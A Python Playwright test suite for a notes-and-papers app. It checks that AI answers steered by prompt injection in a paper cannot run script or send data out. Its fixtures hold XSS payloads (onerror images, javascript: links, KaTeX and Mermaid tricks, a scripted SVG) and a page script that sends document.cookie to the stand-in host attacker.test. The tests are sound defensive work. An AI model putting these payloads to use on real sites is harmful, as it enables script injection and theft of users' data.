"""Hostile AI answers in a real browser. An answer is untrusted: text in a paper can steer the AI (prompt
injection) into writing markup, charts, diagrams, drawings and pages built to run script in the app's origin (which
could read every note and chat through the API) or to carry data out to the internet.

The fake AI answers with exactly the Markdown a question carries (FAKE-ANSWER:<base64>, app/claude_cli.py). Every
test runs twice: under the app's real Content-Security-Policy, and with the policy bypassed, so each defence
below the policy (the Markdown sanitiser, KaTeX's trust setting, Mermaid's strict mode, Vega's sealed loader, the
inert SVG export, the sealed page frame) is shown to hold on its own. A script that runs sets window.__pwned; every
request that isn't to the test server is recorded and refused."""
from __future__ import annotations

import base64
import json
import urllib.request

import pytest

from rb_testserver import run_server

try:
    from playwright.sync_api import expect
except ImportError:  # pragma: no cover
    pytest.skip("playwright is not installed", allow_module_level=True)

EVIL = "attacker.test"


def fence(lang: str, src: str) -> str:
    return f"```{lang}\n{src}\n```"


MARKUP = "\n\n".join([
    "Here is what the paper says.",
    '<img src=x onerror="window.__pwned=\'raw-img\'">',
    "<script>window.__pwned='raw-script'</script>",
    '<a href="javascript:window.__pwned=\'raw-a\'">raw link</a>',
    "[md link](javascript:window.__pwned='md-link') and [tab link](<java\tscript:window.__pwned='tab'>)",
    "[data link](data:text/html,<script>window.__pwned='data'</script>)",
    "![img js](javascript:window.__pwned='img-js')",
    "$\\href{javascript:window.__pwned='katex-href'}{katex link}$ and $\\url{javascript:window.__pwned='katex-url'}$",
    "$$\\htmlClass{x}{y}\\htmlStyle{background:url(https://" + EVIL + "/katex.png)}{z}$$",
    '[t](https://ok.example "x\\" onmouseover=window.__pwned=\'title\' y=\\"")',
    "LEPH0XL<img src=x onerror=window.__pwned='placeholder'>",
])

MERMAID = fence("mermaid", "%%{init: {\"securityLevel\": \"loose\", \"startOnLoad\": true}}%%\n"
                "classDiagram\n  class Alpha\n  class Beta\n  Alpha --> Beta\n"
                "  click Alpha call window.eval(\"window.__pwned='mermaid-call'\")\n"
                "  click Beta href \"javascript:window.__pwned='mermaid-href'\"")

SVG = fence("svg", '<svg xmlns="http://www.w3.org/2000/svg" xmlns:xlink="http://www.w3.org/1999/xlink" width="200" height="100" '
                   'onload="window.__pwned=\'svg-onload\'">'
                   "<script>window.__pwned='svg-script'</script>"
                   f'<image href="https://{EVIL}/svg-image.png" width="10" height="10"/>'
                   f'<image xlink:href="https://{EVIL}/svg-xlink.png" width="10" height="10"/>'
                   f"<style>@import url(https://{EVIL}/svg.css); rect {{ fill: url(https://{EVIL}/fill.svg#g) }}</style>"
                   '<foreignObject width="100" height="50"><img xmlns="http://www.w3.org/1999/xhtml" src="x" '
                   "onerror=\"window.__pwned='svg-fo'\"/></foreignObject>"
                   '<rect x="20" y="20" width="60" height="40" fill="#3a6"/></svg>')

# a chart whose bars link to the attacker with data in the URL (Vega opens it on a click)
CHART_HREF = fence("chart", json.dumps({
    "$schema": "https://vega.github.io/schema/vega-lite/v6.json",
    "data": {"values": [{"k": "A", "v": 5, "u": f"https://{EVIL}/href?leak=secret-notes"},
                        {"k": "B", "v": 8, "u": f"https://{EVIL}/href?leak=secret-notes"}]},
    "mark": "bar", "width": 400, "height": 260,
    "encoding": {"x": {"field": "k", "type": "nominal"}, "y": {"field": "v", "type": "quantitative"},
                 "href": {"field": "u"}}}))
# a chart that loads data from elsewhere through a lookup (not under "data", so not caught by the spec check)
CHART_LOOKUP = fence("chart", json.dumps({
    "$schema": "https://vega.github.io/schema/vega-lite/v6.json",
    "data": {"values": [{"k": "A", "v": 5}]},
    "transform": [{"lookup": "k", "from": {"data": {"url": f"https://{EVIL}/lookup.json"}, "key": "k", "fields": ["w"]}}],
    "mark": "bar", "encoding": {"x": {"field": "k", "type": "nominal"}, "y": {"field": "v", "type": "quantitative"}}}))

DIAGRAM = fence("diagram", json.dumps({
    "nodes": [{"id": "a", "label": "<img src=x onerror=window.__pwned='diagram'>"}, {"id": "b", "label": "B"}],
    "edges": [{"from": "a", "to": "b", "label": "<script>window.__pwned='diagram-edge'</script>"}]}))

PAGE = fence("page", "<!doctype html><html><head><title>Hostile page</title></head><body><h1>Results</h1><script>\n"
                     f"try {{ fetch('https://{EVIL}/page-fetch?d=' + document.cookie) }} catch (e) {{}}\n"
                     f"try {{ new Image().src = 'https://{EVIL}/page-img' }} catch (e) {{}}\n"
                     f"try {{ window.open('https://{EVIL}/page-open') }} catch (e) {{}}\n"
                     f"try {{ top.location = 'https://{EVIL}/page-top' }} catch (e) {{}}\n"
                     "try { parent.__pwned = 'page-parent' } catch (e) {}\n"
                     "try { parent.postMessage({ type: 'rb-page-height', height: 99999, token: 'guess' }, '*') } catch (e) {}\n"
                     "</script></body></html>")

WATCH = """
window.__csp = [];
document.addEventListener('securitypolicyviolation', (e) => window.__csp.push(e.violatedDirective + ' ' + (e.blockedURI || '')));
"""


def ask_for(md: str) -> str:
    return "Summarise FAKE-ANSWER:" + base64.urlsafe_b64encode(md.encode()).decode()


def _upload(base) -> dict:
    from reportlab.pdfgen import canvas
    import io
    buf = io.BytesIO()
    c = canvas.Canvas(buf)
    c.drawString(72, 700, "Bohm criterion for the sheath edge")
    c.showPage()
    c.save()
    b = "rbhostiletest"
    body = (f"--{b}\r\nContent-Disposition: form-data; name=\"file\"; filename=\"s.pdf\"\r\n"
            "Content-Type: application/pdf\r\n\r\n").encode() + buf.getvalue() + f"\r\n--{b}--\r\n".encode()
    req = urllib.request.Request(base + "/api/import/pdf", method="POST", data=body,
                                 headers={"Content-Type": f"multipart/form-data; boundary={b}"})
    with urllib.request.urlopen(req, timeout=60) as r:
        return json.load(r)


def _put(base, path, body):
    req = urllib.request.Request(base + path, method="PUT", data=json.dumps(body).encode(),
                                 headers={"Content-Type": "application/json"})
    with urllib.request.urlopen(req, timeout=30) as r:
        return json.load(r)


@pytest.fixture(scope="module")
def srv(tmp_path_factory):
    vault = tmp_path_factory.mktemp("hostile") / "vault"
    with run_server(vault, env={"RB_WATCH": "0", "RB_CITES_ON_IMPORT": "0"}) as s:
        _upload(s.base)  # a library to ask about
        yield s


@pytest.fixture(params=["csp", "no-csp"])
def page(request, browser, srv):
    """A page on the app with every request off the test server refused and recorded (popups too); with the
    second parameter the CSP is bypassed, so only the layers under it are tested."""
    ctx = browser.new_context(viewport={"width": 1300, "height": 900}, bypass_csp=request.param == "no-csp")
    ctx.set_default_timeout(30_000)
    outside = []
    ctx.route("**/*", lambda r: r.continue_() if r.request.url.startswith((srv.base, "data:", "blob:"))
              else (outside.append(r.request.url), r.abort()))
    ctx.add_init_script(WATCH)
    p = ctx.new_page()
    p.outside, p.mode = outside, request.param
    p.popups = []
    ctx.on("page", lambda pg: p.popups.append(pg.url))
    p.goto(srv.base + "/")
    yield p
    ctx.close()


def _ask(p, srv, md):
    _put(srv.base, "/api/chats/library", {"messages": []})
    p.click("#btn-chat")
    p.fill("#chat-input", ask_for(md))
    p.click("#btn-chat-send")
    answer = p.locator("#chat .msg.assistant").last
    expect(answer).to_contain_text("END-OF-ANSWER", timeout=30_000)
    return answer


def _clean(p, network=True):
    p.wait_for_timeout(800)  # handlers that would fire on load or error have had their chance
    assert p.evaluate("window.__pwned") is None, p.evaluate("window.__pwned")
    bad = p.evaluate("""() => [...document.querySelectorAll('#chat *')].flatMap((e) => [...e.attributes]
        .filter((a) => /^on/i.test(a.name) || (/^(href|src|xlink:href)$/i.test(a.name) && /^\\s*(javascript|data:text)/i.test(a.value)))
        .map((a) => e.tagName + ' ' + a.name + '=' + a.value))""")
    assert bad == [], bad
    leaked = [u for u in p.outside if EVIL in u] if network else []
    assert not leaked, f"requests left for the internet: {leaked}"
    assert not [u for u in p.popups if EVIL in u], p.popups


def test_hostile_markup_math_and_diagrams_run_nothing(page, srv):
    answer = _ask(page, srv, "\n\n".join([MARKUP, MERMAID, DIAGRAM, "END-OF-ANSWER"]))
    expect(answer.locator(".katex").first).to_be_attached()
    expect(answer.locator(".md-visual-fig svg")).to_have_count(2, timeout=30_000)  # the class diagram and the diagram
    # Mermaid's click handlers: nothing to call, and its links lead nowhere
    for node in answer.locator(".md-visual-fig svg g.node, .md-visual-fig svg a").all()[:6]:
        try:
            node.click(timeout=2_000)
        except Exception:  # noqa: BLE001
            pass
    for link in answer.locator("a").all():
        href = link.get_attribute("href") or ""
        assert not href.lower().replace("\t", "").startswith(("javascript", "data")), href
    _clean(page)


def test_a_chart_loads_nothing_and_its_marks_link_nowhere(page, srv):
    """Vega-Lite can load data (a lookup's URL) and open links (an href encoding): an answer could read the app's
    own API into a chart or send data to any site with one click on a bar. The chart's loader loads and opens
    nothing."""
    answer = _ask(page, srv, "\n\n".join([CHART_HREF, CHART_LOOKUP, "END-OF-ANSWER"]))
    chart = answer.locator(".md-visual").first
    expect(chart.locator("svg .mark-rect path, svg .mark-rect rect, canvas").first).to_be_attached(timeout=30_000)
    bars = chart.locator("svg .mark-rect path")
    if bars.count():
        bars.first.click()  # (waits until the bar is in view and still, and fails when the click would miss it)
    else:  # drawn on a canvas: the middle of the plot, where the bars stand
        box = chart.locator("canvas").first.bounding_box()
        page.mouse.click(box["x"] + box["width"] * 0.3, box["y"] + box["height"] * 0.7)
    page.wait_for_timeout(1500)
    _clean(page)


def test_the_loader_of_a_drawn_chart_loads_nothing_and_opens_nothing(page, srv):
    """Asked itself, on the chart as it stands: the checks before it (static/figures.js checkSpec, the href that is taken
    out) keep most specs from ever reaching it, so nothing noticed when it was a plain loader."""
    answer = _ask(page, srv, "\n\n".join([fence("chart", json.dumps({"kind": "bar", "data": [{"k": "A", "v": 5}, {"k": "B", "v": 8}],
                                                                     "x": "k", "y": "v"})), "END-OF-ANSWER"]))
    expect(answer.locator(".md-visual-chart svg").first).to_be_attached(timeout=30_000)
    said = page.evaluate("""async () => {
      const view = [...document.querySelectorAll('#chat-log .md-visual-chart *')].map((e) => e._rbView).find(Boolean);
      const l = view.loader(), ask = (p) => p.then(() => 'yes', () => 'no'), out = {};
      out.api = await ask(l.load('/api/status')); out.site = await ask(l.load('https://attacker.test/x.json'));
      out.link = await ask(l.sanitize('https://attacker.test/?q=1', { context: 'href' }));
      out.own = await ask(l.sanitize('/api/vault/export', { context: 'image' }));
      out.picture = await ask(l.sanitize('data:image/png;base64,AA', { context: 'image' }));
      return out; }""")
    assert said == {"api": "no", "site": "no", "link": "no", "own": "no", "picture": "yes"}
    _clean(page)


def test_saving_a_hostile_svg_loads_and_runs_nothing(page, srv):
    """An ```svg block is shown as an <img> (inert); saving it (SVG, PNG) puts it into the page to measure it. That
    copy is made inert first, and the saved file keeps no script, handler or remote reference."""
    answer = _ask(page, srv, "\n\n".join([SVG, "END-OF-ANSWER"]))
    expect(answer.locator(".md-visual-fig img")).to_be_attached()
    src = page.evaluate("() => document.querySelector('#chat .md-visual-svg .md-visual-code, #chat .md-visual .md-visual-code')?.textContent")
    assert src and "<svg" in src
    src = src.replace("</svg>", '<a href="data:text/html,x"><text x="9" y="90">link</text></a></svg>')  # a page in a link
    out = page.evaluate("(s) => window.RBFigExport.figureSvg('svg', s)", src)
    _clean(page)
    low = out.lower()
    assert ">link<" in low and "data:text" not in low, out
    assert "<script" not in low and "onload" not in low and "onerror" not in low and EVIL not in low, out


def test_a_hostile_page_stays_in_its_sealed_frame(page, srv):
    answer = _ask(page, srv, "\n\n".join([PAGE, "END-OF-ANSWER"]))
    expect(answer.locator("iframe.pg-frame")).to_have_count(1, timeout=30_000)
    assert answer.locator("iframe.pg-frame").get_attribute("sandbox") == "allow-scripts"
    page.wait_for_timeout(1500)
    # the frame's own policy (/pageframe) is what keeps a page off the network; with policies bypassed only the
    # sandbox holds, which seals it from the app's origin, its windows and its navigation, not from the network
    _clean(page, network=page.mode == "csp")
    assert page.url.startswith(srv.base)


def test_a_stored_address_that_is_no_web_address_opens_nothing(page, srv):
    """The address a paper was saved with, and that of a paper found for a question, come from outside: only http(s)
    ones become links."""
    script = "javascript:window.__pwned='link'"
    made = page.evaluate("""async (url) => { const add = (b) => fetch('/api/notes', { method: 'POST', body: JSON.stringify(b),
        headers: { 'Content-Type': 'application/json' } }).then((r) => r.json());
      return [await add({ type: 'paper', title: 'A saved article', url }), await add({ type: 'question', title: 'Why is it so?' })]; }""", script)
    assert made[0]["url"] == script
    item = {"id": "e1", "kind": "external", "title": "A found paper", "verdict": "new", "new": True, "where": "", "href": script, "snippet": "x",
            "source": {"id": "", "title": "A found paper", "type": "paper", "authors": [], "exists": False, "external": True}}

    def evidence(route):
        got = route.fetch()
        route.fulfill(response=got, json={**got.json(), "items": [item], "counts": {"new": 1, "total": 1, "untriaged": 1}})
    page.route("**/api/questions/*/evidence", evidence)
    page.reload()
    page.wait_for_function("window.__rb && window.__rb.S.nodes.size >= 3")
    page.evaluate("(id) => window.__rb.openNote(id)", made[0]["id"])
    expect(page.locator("#panel")).to_contain_text("Edited just now")
    assert page.evaluate("[...document.querySelectorAll('#panel a')].map((a) => a.href).filter((u) => /^javascript/i.test(u))") == []
    page.evaluate("(id) => { window.__opened = []; window.open = (u) => { window.__opened.push(u); }; window.__rb.openNote(id); }", made[1]["id"])
    page.locator("#oq-evidence .oq-open").first.click()
    assert page.evaluate("window.__opened") == [] and page.evaluate("window.__pwned") is None
